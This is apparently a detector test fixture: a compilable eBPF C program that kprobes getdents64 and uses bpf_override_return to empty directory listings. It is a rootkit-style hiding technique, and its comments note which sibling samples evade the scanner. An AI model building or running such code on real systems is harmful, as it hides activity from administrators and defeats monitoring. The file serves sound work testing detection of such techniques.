/*
 * hide_override_trunc.bpf.c — BEHAVIOR: hide output by truncating a syscall return.
 * Multi-step targeting then a trailing-content hide. HONEST WALL: the truncation primitive
 * bpf_override_return #58 is on the watched set, so this scans CAUGHT — included for behavior
 * variety and to show the hide-by-truncation route hits a watched chokepoint.
 *   bpf_get_current_pid_tgid #14  target: pid
 *   bpf_get_current_comm     #16  target: match the process
 *   bpf_override_return      #58  shorten the return (hide trailing entries)  <- watched -> caught
 * Contrast deny_fmod_ret.bpf.c (program-type return override, no helper, missed) and
 * read_fmod_ret in hide-from-read/. Static-analysis fixture.
 * Build: clang -O2 -g -target bpf -c hide_override_trunc.bpf.c -o hide_override_trunc.bpf.o
 */
static unsigned long long (*bpf_get_current_pid_tgid)(void) = (void *)14;
static long (*bpf_get_current_comm)(void *buf, unsigned int size) = (void *)16;
static long (*bpf_override_return)(void *ctx, unsigned long rc) = (void *)58;

char comm[16];

__attribute__((section("kprobe/getdents64"), used))
int hide_override_trunc(void *ctx)
{
	unsigned long long pid = bpf_get_current_pid_tgid();   /* 14 — target */
	bpf_get_current_comm(comm, sizeof(comm));             /* 16 — match process */
	bpf_override_return(ctx, 0);                          /* 58 — truncate (watched) */
	return (int)pid;
}
char _license[] __attribute__((section("license"), used)) = "GPL";
